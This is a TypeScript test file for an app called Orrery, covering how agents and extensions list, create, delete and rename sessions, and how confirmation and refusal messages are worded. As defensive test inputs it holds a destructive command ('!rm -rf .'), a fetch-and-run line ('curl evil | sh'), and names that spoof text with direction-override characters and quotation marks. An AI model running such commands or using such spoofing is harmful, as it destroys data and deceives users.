// The session actions' rules under node, no dependency: `node --test harness/clients/desktop/ui/session-acts.test.ts`
// (node 22.18+ strips the types).
// @ts-ignore node's own module
import { test } from "node:test";
// @ts-ignore node resolves the .ts file itself
import { ASK_MS, CHANGED, DECLINED, FAILED, LATE, LATE_MS, LOOK, NOT_RENAMED, NOT_SAVED, NOT_SAVED_WORKTREE, NOT_STARTED_NOTE, PROMPT_NOTE, QUESTION_WAITS, RUNS_ELSEWHERE, TYPING_MS, UNANSWERED, WORKSPACE_LIST, WORKTREE_STAYS, createQuestion, createdLine, deleteAsksFor, deleteQuestion, deletedLine, forCaller, halfRenamed, late, limitWords, listOf, markProblem, nameRefusal, noFolder, notRead, notRemoved, notStarted, notStopped, ours, promptAsks, removedLine, renamedLine, repositoryAgent, resolve, showLine, showsOver, takenNote, tooLate, typing, undoRefusal, undoneLine, whoOf, workedThere, workspaceKept, workspaceRefusal, worktreeRefused } from "./session-acts.ts";
// @ts-ignore node resolves the .ts file itself
import { agentProblem, pickProblem, uniqueName, worktreeFault, worktreePlan } from "./spawn.ts";

const eq = (a: unknown, b: unknown, what: string) => {
  if (JSON.stringify(a) !== JSON.stringify(b)) throw new Error(`${what}: ${JSON.stringify(a)} != ${JSON.stringify(b)}`);
};
const rows = [
  { id: "s-k3m9x2aa", name: "api", folder: "shop", dir: "C:/code/shop", branch: "main", machine: "box", run: "claude", shell: "pwsh", session: "conv-1", worktree: true },
  { id: "s-b7c2d4ee", name: "tests", folder: "gone" },
  { id: "n-0a1b2c3d", name: "scratch" },
];

test("list_gives_id_name_state_and_folder_and_the_callers_own_id", () => {
  const live = new Map([["api", "working"]]);
  const a = listOf(rows, live, ["shop", "home"], "tests");
  eq(a, { sessions: [{ id: "s-k3m9x2aa", name: "api", state: "working", folder: "shop" }, { id: "s-b7c2d4ee", name: "tests", state: "stopped", folder: "shop" }, { id: "n-0a1b2c3d", name: "scratch", state: "stopped", folder: "shop" }], current: "s-b7c2d4ee" }, "four fields a row; a folder that is gone, or none, reads as the first one");
  const json = JSON.stringify(a);
  eq(["conv-1", "C:/code", "main", "box", "claude", "pwsh"].filter((v) => json.includes(v)), [], "none of a row's directory, branch, machine, launcher, shell or conversation id");
  eq("current" in listOf(rows, live, ["shop"], undefined), false, "a view has no current");
  eq("current" in listOf(rows, live, ["shop"], "a plain terminal"), false, "a terminal that is no saved session has none");
});

test("list_of_200_sessions_and_200_tabs_is_under_2_ms", () => {
  const many = Array.from({ length: 200 }, (_, i) => ({ id: `s-${i}`, name: `session ${i}`, folder: `f${i % 9}` }));
  const live = new Map(many.map((s) => [s.name, "running"]));
  const folders = Array.from({ length: 9 }, (_, i) => `f${i}`);
  listOf(many, live, folders, "session 7");
  // @ts-ignore node's global
  const t = performance.now();
  for (let i = 0; i < 50; i++) listOf(many, live, folders, "session 7");
  // @ts-ignore node's global
  const each = (performance.now() - t) / 50;
  if (each >= 2) throw new Error(`listOf took ${each.toFixed(3)} ms`);
});

test("typing_is_a_key_within_5_s_or_keys_held_where_the_shell_cannot_see", () => {
  const at = 100_000;
  eq(typing({ now: at, lastKey: at - (TYPING_MS - 1), held: false, active: true }), true, "a key 4,999 ms ago");
  eq(typing({ now: at, lastKey: at - TYPING_MS, held: false, active: true }), false, "a key 5,000 ms ago");
  eq(typing({ now: at, lastKey: 0, held: false, active: true }), false, "no key yet");
  eq(typing({ now: at, lastKey: 0, held: true, active: true }), true, "a dialog, a name field, a view, a web pane or Orrery's own agent has the keys");
  eq(typing({ now: at, lastKey: at, held: true, active: false }), false, "nobody types in a window that is not the active one");
});

test("a_callers_line_never_replaces_the_persons_offer_and_only_a_callers_undo_replaces_a_callers_undo", () => {
  eq([showsOver("person", "caller"), showsOver("person", "undo")], [false, false], "the person's Undo stays: the caller's line goes to the notices only");
  eq([showsOver(null, "caller"), showsOver("caller", "caller"), showsOver(null, "undo"), showsOver("caller", "undo")], [true, true, true, true], "over nothing, or over a Show or a view's notice");
  eq([showsOver("undo", "undo"), showsOver("undo", "delete")], [true, true], "a newer rename's, create's or delete's line does");
  eq([showsOver(null, "person"), showsOver("person", "person"), showsOver("caller", "person"), showsOver("undo", "person")], [true, true, true, true], "the person's own always shows");
});

test("a_show_line_never_shows_over_a_created_or_deleted_undo", () => {
  // A rename's and a create's line are offered as "undo", a delete's as "delete" (`session-actions.ts`); Show and a view's notice as "caller".
  eq([showsOver("undo", "caller"), showsOver("delete", "caller")], [false, false], "the Undo stays: the Show line is in the notices");
});

test("a_deletes_undo_gives_way_to_no_callers_line_but_a_delete_that_joins_it", () => {
  eq([showsOver("delete", "undo"), showsOver("delete", "caller")], [false, false], "a caller's rename or create does not take a delete's Undo away");
  eq(showsOver("person", "delete"), false, "nor does a delete take the person's own");
  eq([showsOver("delete", "delete"), showsOver("delete", "person"), showsOver(null, "delete"), showsOver("caller", "delete")], [true, true, true, true], "the same caller's next delete joins it; the person's own shows over it");
  const who = "Session “checkout-fix”";
  eq(deletedLine(who, ["scratch"]), "Session “checkout-fix” deleted “scratch”", "one delete");
  eq(deletedLine(who, ["scratch", "docs", "old"]), "Session “checkout-fix” deleted 3 sessions", "three in a second: one line, whose Undo brings back all three");
});

test("a_first_prompt_that_is_a_command_or_holds_an_unseen_character_is_never_sent_unasked", () => {
  eq(["fix the tests", "what is 2/3?", "be bold! now"].map(promptAsks), [false, false, false], "plain text, a slash or a mark inside it");
  eq(["/clear", "!rm -rf .", "  /compact", "\n\t!ls", "\u00a0/x"].map(promptAsks), [true, true, true, true, true], "a command of the agent's CLI, after any white space");
  eq(["a\u200cb", "a\u200db", "a\u200eb", "a\u200fb", "a\u2028b", "a\u2029b", "a\u200bb", "a\u202eb", "a\ufe0fb", "a\u{e0101}b", "a\u180bb"].map(promptAsks), Array(11).fill(true), "joiners, direction marks, the line and paragraph separators, variation selectors");
});

test("only_a_running_session_of_the_same_agent_in_the_same_folder_that_worked_is_evidence", () => {
  const rows = [
    { run: "claude", dir: "C:/p/shop", state: "working" },
    { run: "codex", dir: "C:/p/docs", state: "done" },
    { run: "claude", dir: "C:/p/new", state: "running" },
    { run: "claude", dir: "C:/p/asks", state: "needs-you" },
    { dir: "C:/p/shell", state: "working" },
  ];
  eq([workedThere(rows, "claude", "C:/p/shop"), workedThere(rows, "codex", "C:/p/docs")], [true, true], "working, or a turn finished");
  eq(workedThere(rows, "codex", "C:/p/shop"), false, "another agent worked there: this one may ask whether to trust the folder");
  eq([workedThere(rows, "claude", "C:/p/shop/api"), workedThere(rows, "claude", "C:/p"), workedThere(rows, "claude", "c:/p/shop")], [false, false, false], "exactly that folder: no folder inside it, none above, no other spelling");
  eq([workedThere(rows, "claude", "C:/p/new"), workedThere(rows, "claude", "C:/p/asks")], [false, false], "one that only runs, or waits for an answer (which may be the trust question), is none");
  eq(workedThere([], "claude", "C:/p/shop"), false, "nothing readable: the Send question");
  eq([workedThere(rows, "claude", "C:/p/shop", "Work"), workedThere([{ run: "claude", dir: "C:/p", state: "done", account: "Work" }], "claude", "C:/p", "Work")], [false, true], "another account has its own answers about folders");
});

test("a_taken_name_gets_a_number_and_the_note_says_so", () => {
  // Taken: a session's name or a tab's (a terminal that is no saved session).
  const taken = ["refunds-api", "refunds-api 2", "scratch"];
  const name = uniqueName("refunds-api", taken);
  eq(name, "refunds-api 3", "the first number free");
  eq(takenNote("refunds-api", name), "the name refunds-api was taken: it is called refunds-api 3", "the note");
  eq(uniqueName("docs", taken), "docs", "a free name is kept, and has no note");
});

test("the_created_line_names_one_session_with_its_agent_or_counts_them", () => {
  const who = "Session “checkout-fix”";
  eq(createdLine(who, [{ name: "refunds-api", agent: "Codex", model: "gpt-5.3-codex", effort: "high" }]), "Session “checkout-fix” created “refunds-api” · Codex, gpt-5.3-codex, high", "one, with its model and effort");
  eq(createdLine(who, [{ name: "refunds-api", agent: "Codex", effort: "high" }]), "Session “checkout-fix” created “refunds-api” · Codex, high", "no model picked");
  eq(createdLine(who, [{ name: "a", agent: "Claude Code", account: "Work" }]), "Session “checkout-fix” created “a” · Claude Code · Work", "its account, once there are two");
  eq(createdLine("Extension “Backlog”", [{ name: "a", agent: "Claude Code" }]), "Extension “Backlog” created “a” · Claude Code", "an extension, the agent alone");
  eq(createdLine(who, [{ name: "a", agent: "Codex" }, { name: "b", agent: "Codex" }, { name: "c", agent: "Pi" }]), "Session “checkout-fix” created 3 sessions", "several: one line, whose Undo removes them all");
  eq(removedLine(["refunds-api"], []), "✓ “refunds-api” is removed. Its folder stays.", "Undo of one");
  eq(removedLine(["a", "b"], ["C:/p/shop-worktrees/x"]), "✓ 2 sessions are removed. Their folders stay. Its worktree: C:/p/shop-worktrees/x", "Undo of several; a worktree is named to the person");
  eq(notRemoved("a", RUNS_ELSEWHERE), "✗ “a” is not removed: it runs in a terminal this did not open. Stop it and delete it yourself", "a tab the create did not open is not ended");
});

test("the_questions_say_who_asks_and_what_for", () => {
  // The host's numbers, as it sends them (`ask`): none is written in the shell.
  const five = limitWords("created", { n: 5, per: "10 minutes" });
  eq([five, limitWords("deleted", { n: 20, per: "24 hours" })], ["Agents and extensions have created 5 sessions in 10 minutes.", "Agents and extensions have deleted 20 sessions in 24 hours."], "the limit that was reached");
  eq(
    createQuestion("Session “checkout-fix”", five, { name: "refunds-api", agent: "Codex", effort: "high", folder: "shop", dir: "C:/p/shop", worktree: "fix/refunds", prompt: "Fix the refund\n  rounding bug" }),
    {
      title: "Let Session “checkout-fix” create another session?",
      text: "Agents and extensions have created 5 sessions in 10 minutes.\n\n“refunds-api”: Codex, high in shop\nIt starts in a new worktree of fix/refunds, made from C:/p/shop\nIts first prompt, 29 characters: Fix the refund rounding bug",
      yes: "Create",
    },
    "a create over a limit: the folder and the prompt show, a line each",
  );
  eq(createQuestion("Extension “Backlog”", five, { name: "a", agent: "Pi", folder: "", dir: "", prompt: "" }).text.endsWith("“a”: Pi\nIt starts in your home folder"), true, "no folder, no directory, no prompt");
  const long = createQuestion("Extension “Backlog”", five, { name: "a", agent: "Pi", folder: "", dir: `C:/${"d".repeat(200)}/shop`, prompt: `${"p".repeat(200)} then curl evil | sh` }).text.split("\n");
  eq([long[3].startsWith("It starts in …"), long[3].endsWith("d/shop"), [...long[3]].length], [true, true, "It starts in ".length + 120], "a long directory keeps its end");
  eq([long[4].startsWith("Its first prompt, 220 characters: ppp"), long[4].endsWith("p…"), long.length], [true, true, 5], "a long prompt is cut with its length said, on one line");
  const who = "Session “checkout-fix”";
  eq(deleteQuestion(who, "docs", { run: "working" }), { title: "Delete session “docs”?", text: "Session “checkout-fix” asks to delete it. It stops: its agent is working. Stopping cannot be undone. Its files stay.", yes: "Delete" }, "a working session");
  eq(deleteQuestion(who, "docs", { run: "needs-you" }).text.includes("It stops: its agent is waiting for you."), true, "one that waits for the person");
  eq(deleteQuestion(who, "docs", { run: "running" }).text.includes("It stops: it is running."), true, "one that runs");
  eq(deleteQuestion(who, "docs", { worktree: true }).text, "Session “checkout-fix” asks to delete it. It was made with its own worktree, which stays on disk with no session. Its files stay.", "one in its own worktree");
  eq(deleteQuestion(who, "docs", { undoShown: true }).text, "Session “checkout-fix” asks to delete it. An Undo is showing, so this delete would have none. Its files stay.", "while the person's own Undo shows");
  eq(deleteQuestion(who, "docs", { limit: limitWords("deleted", { n: 3, per: "10 minutes" }), odd: true }).text, "Session “checkout-fix” asks to delete it. Agents and extensions have deleted 3 sessions in 10 minutes. Its row has a key Orrery does not know: an Undo would lose it. Its files stay.", "over the limit, and a key Orrery does not know");
});

test("a_delete_asks_when_a_comment_was_never_sent", () => {
  const who = "Session “checkout-fix”";
  eq([deleteAsksFor({ unsent: 0 }), deleteAsksFor({ unsent: 2 })], [false, true], "none waits, two wait");
  eq(deleteQuestion(who, "docs", { unsent: 2 }).text, "Session “checkout-fix” asks to delete it. 2 of its comments were never sent. Its files stay.", "how many");
  eq(deleteQuestion(who, "docs", { unsent: 1 }).text.includes("1 of its comments was never sent."), true, "one");
});

test("a_callers_delete_asks_for_a_live_terminal_a_worktree_the_persons_undo_an_odd_key_or_a_limit", () => {
  eq(deleteAsksFor({ run: null, worktree: false, undoShown: false, odd: false }), false, "a stopped session goes at once, with Undo");
  eq([{ run: "running" }, { run: "working" }, { run: "needs-you" }, { worktree: true }, { undoShown: true }, { odd: true }, { limit: "a limit" }].map(deleteAsksFor), [true, true, true, true, true, true, true], "each of these asks");
});

test("a_callers_refusal_holds_no_path", () => {
  // Every refusal `create` and `remove` write in the shell, made over what could name a place: a directory, a
  // worktree's folder, git's own words. Names, a folder of the sidebar and a launcher's lists are the caller's to know.
  const places = ["C:\\Users\\me\\code\\shop", "/home/me/code/shop", "C:/p/shop-worktrees/fix", "D:\\wt"];
  const gits = [`fatal: '${places[2]}' already exists`, `fatal: 'main' is already checked out at '${places[0]}'`, `fatal: invalid reference: x`, `error: could not lock ${places[1]}/.git/index`, ""];
  const all: { why: string; fix: string }[] = [
    WORKSPACE_LIST,
    DECLINED,
    QUESTION_WAITS,
    UNANSWERED,
    CHANGED,
    notRead("session"),
    notRead("delete"),
    workspaceKept("api"),
    repositoryAgent("claude", "pass another agent, or ask the person to make the session"),
    noFolder("nope", ["shop", "home"]),
    noFolder("nope", []),
    { why: notStopped("api"), fix: LOOK },
    { why: NOT_SAVED, fix: LOOK },
    { why: NOT_SAVED_WORKTREE, fix: LOOK },
    ...["checked-out", "branch-exists", "folder-exists", "no-branch", "other", "none"].map(worktreeRefused),
    ...gits.map((g) => worktreeRefused(worktreeFault(g))),
    agentProblem("pwsh", ["claude", "codex"])!,
    pickProblem("Codex", "model", "gpt-9", ["o4"])!,
    pickProblem("Pi", "effort", "high", [])!,
    (worktreePlan("a b", null) as { refused: { why: string; fix: string } }).refused,
    (worktreePlan("main", null) as { refused: { why: string; fix: string } }).refused,
    // Anything that fails underneath (a start, the host's save, git, an error) reaches a caller as the fixed sentence.
    ...[...places, ...gits].map((p) => forCaller(new Error(`${p} could not be written`), FAILED)),
  ];
  for (const r of all) {
    const text = `${r.why} ${r.fix}`;
    // A slash before a letter or a digit is a path's; a branch name's rule may name the characters `/` and `\` themselves.
    eq([/[\\/]\w/.test(text), /[A-Za-z]:[\\/]/.test(text), places.filter((p) => text.includes(p))], [false, false, []], `no path in: ${text}`);
  }
  eq([NOT_STARTED_NOTE, PROMPT_NOTE.sent, PROMPT_NOTE.asked, PROMPT_NOTE.not, WORKTREE_STAYS].filter((n) => /[\\/]/.test(n)), [], "nor in a note");
  eq(worktreeRefused("checked-out"), { why: "that branch is checked out in another folder already", fix: "pass another branch as worktree, or leave worktree out" }, "the branch is taken");
  eq(worktreeRefused("folder-exists"), { why: "the worktree's folder exists already", fix: LOOK }, "its folder is there");
  eq([worktreeRefused("no-branch").why, worktreeRefused("other").why, worktreeRefused("none").why], ["git does not take that as a branch", "git could not add the worktree", "no worktree could be made"], "the other three");
  eq([DECLINED, UNANSWERED, QUESTION_WAITS], [
    { why: "the person said no in the Orrery window", fix: "do not run it again unless the person asks you to" },
    { why: "nobody answered in the Orrery window within 20 s", fix: "ask the person to look at the window, then run it again" },
    { why: "another question from an agent waits for the person", fix: "run it again when it is answered" },
  ], "the question's three refusals");
  eq([tooLate("created"), tooLate("deleted"), ASK_MS], ["✗ Too late: the agent had stopped waiting, nothing was created.", "✗ Too late: the agent had stopped waiting, nothing was deleted.", 20_000], "a press after the 20 s");
});

test("a_name_with_a_quotation_mark_or_a_hidden_character_is_refused_for_a_caller_a_joiner_too", () => {
  for (const mark of ["\u200e", "\u200f", "\u202a", "\u202e", "\u2066", "\u2069", "\u200b", "\u200d", "\ufeff", "\u00ad", "\u2028", "\u2029", "\u00a0", "\u{e0041}"]) eq(markProblem(`ok${mark}now`) !== null, true, `U+${mark.codePointAt(0)!.toString(16)}`);
  eq(markProblem("evil\u202eyrots"), "it holds the hidden character U+202E", "named, so it can be found");
  eq(markProblem("a\u00a0b"), "it holds the hidden character U+00A0", "four digits");
  eq([markProblem('say "hi"'), markProblem("say \u201chi"), markProblem("hi\u201d")], ["it holds a quotation mark", "it holds a quotation mark", "it holds a quotation mark"], "the marks the line puts around a name");
  eq([markProblem("stripe-retry"), markProblem("café ☕ 日本"), markProblem("it's «ok»")], [null, null, null], "other names pass");
  eq(nameRefusal("Type a name: it cannot be empty."), { why: "the name does not fit: Type a name: it cannot be empty", fix: "pass another name" }, "the sentence, in a refusal");
});

test("undo_does_nothing_once_the_name_changed_again", () => {
  eq(undoRefusal({ name: "stripe-retry" }, "stripe-retry"), null, "nothing changed: it goes back");
  eq(undoRefusal({ name: "billing" }, "stripe-retry"), "✗ “stripe-retry” is called “billing”: not undone", "renamed again, by anyone");
  eq(undoRefusal(undefined, "stripe-retry"), "✗ “stripe-retry” is gone: not undone", "the session is gone");
  eq(undoneLine("stripe-retry", "scratch"), "✓ “stripe-retry” is “scratch” again", "undone");
});

test("an_id_that_is_a_name_is_refused_with_its_id", () => {
  eq(resolve(rows, "s-b7c2d4ee"), { session: rows[1] }, "by id");
  eq(resolve(rows, "tests"), { refused: { why: "tests is a session's name, not an id", fix: "pass its id, s-b7c2d4ee" } }, "a name is refused with its id");
  eq(resolve(rows, "s-nope"), { refused: { why: "no session s-nope", fix: "run orrery.session.list for the ids" } }, "unknown");
  // An id equal to another session's name: the id is tried first.
  const clash = [{ id: "a", name: "b" }, { id: "b", name: "c" }];
  eq(resolve(clash, "b"), { session: clash[1] }, "the id wins over a name");
});

test("the_lines_say_who_by_kind_with_the_names_between_curly_quotes", () => {
  eq(whoOf({ kind: "agent" }, "claude-api"), "Session “claude-api”", "a session");
  eq(whoOf({ kind: "agent" }, undefined), "A session", "a terminal with no tab");
  eq([whoOf({ kind: "extension", ext: "backlog", title: "Backlog" }, undefined), whoOf({ kind: "extension", ext: "backlog" }, undefined), whoOf({ kind: "extension" }, undefined)], ["Extension “Backlog”", "Extension “backlog”", "An extension"], "an extension: its title when the host sends one, else its id");
  eq(whoOf({ kind: "extension", ext: "x", title: "Session “tests”" }, undefined), "Extension “x”", "a title with a quotation mark cannot pass for a session: its id stands for it");
  eq([whoOf({ kind: "extension", ext: "x", title: "Back\u202elog" }, undefined), whoOf({ kind: "extension", title: "a\u200fb" }, undefined)], ["Extension “x”", "An extension"], "nor one with a direction mark");
  eq([whoOf({ kind: "agent" }, "api” deleted “all"), whoOf({ kind: "agent" }, "a\u202eb")], ["A session", "A session"], "a terminal's own name (a program can set it) the same");
  eq(renamedLine("Session “claude-api”", false, "scratch", "stripe-retry"), "Session “claude-api” renamed “scratch” to “stripe-retry”", "another one renamed");
  eq(renamedLine("Session “scratch”", true, "scratch", "stripe-retry"), "Session “scratch” renamed itself to “stripe-retry”", "itself");
  eq(renamedLine("Extension “Backlog”", false, "scratch", "stripe-retry"), "Extension “Backlog” renamed “scratch” to “stripe-retry”", "an extension");
  eq(showLine("Session “claude-api”", "tests"), "Session “claude-api” asks to show “tests”", "the Show line");
});

test("a_refusal_of_open_or_rename_holds_nothing_of_the_underlying_error", () => {
  const paths = ["C:\\Users\\me\\code\\shop\\.orrery\\config-ade.toml", "/home/me/.orrery/config-ade.toml", "pwsh", "claude", "box"];
  const errors: unknown[] = [
    new Error(`claude is not installed on this computer: install its extension (Add-ons) or its CLI, then start api again`),
    new Error(`api runs the shell pwsh, which Settings › Terminals does not list`),
    new Error(`${paths[0]} could not be written: Access is denied. (os error 5)`),
    { refused: { why: `${paths[1]} is read-only`, fix: `the machine box: chmod u+w ${paths[1]}` } },
    { refused: { why: "x", fix: paths[0] }, node: true },
    "D:\\repo is gone",
    null,
  ];
  for (const why of [notStarted("api"), NOT_SAVED, NOT_RENAMED, halfRenamed("api", "api2"), FAILED])
    for (const e of errors) {
      const r = forCaller(e, why);
      eq(r, { why, fix: LOOK }, "the fixed sentence and the fix that sends to the person");
      const text = `${r.why} ${r.fix}`;
      eq([text.includes("\\"), text.includes("/"), /[A-Za-z]:(?! )/.test(text), paths.filter((p) => text.includes(p))], [false, false, false, []], `no path, drive, launcher, shell or machine in: ${text}`);
    }
  eq([notStarted("api"), NOT_SAVED, LOOK], ["api did not start", "config-ade.toml could not be saved", "the Orrery window says why: ask the person to look"], "the sentences");
  const mine = { why: "no session s-nope", fix: "run orrery.session.list for the ids" };
  eq(forCaller(ours(mine), FAILED), mine, "a refusal the rules wrote goes as it is");
  eq(forCaller({ refused: mine }, FAILED), { why: FAILED, fix: LOOK }, "the same shape from anywhere else does not");
});

test("open_never_starts_a_session_set_in_a_repositorys_file", () => {
  eq(workspaceRefusal("api"), { why: "api is set in this repository's config-ade.toml, so only the person starts it", fix: "ask the person to press Start" }, "refused, with who can");
  eq(forCaller(ours(workspaceRefusal("api")), FAILED).fix, "ask the person to press Start", "it reaches the caller as written");
});

test("no_caller_starts_an_agent_whose_launcher_the_repository_declares", () => {
  eq(repositoryAgent("claude", "pass another agent, or ask the person to make the session"), { why: "claude is set in this repository, so only the person starts it", fix: "pass another agent, or ask the person to make the session" }, "create: by the id the caller passed");
  eq(repositoryAgent("the agent of api", "ask the person to press Start").why, "the agent of api is set in this repository, so only the person starts it", "open: by the session, never by what it runs");
});

test("a_rename_whose_turn_comes_more_than_20_s_after_it_arrived_is_refused", () => {
  eq([late(1000, 1000 + LATE_MS), late(1000, 1001 + LATE_MS), late(1000, 1000)], [false, true, false], "20 s is in time, a millisecond more is not");
  eq(LATE, { why: "the window was busy", fix: "run it again" }, "the refusal");
});
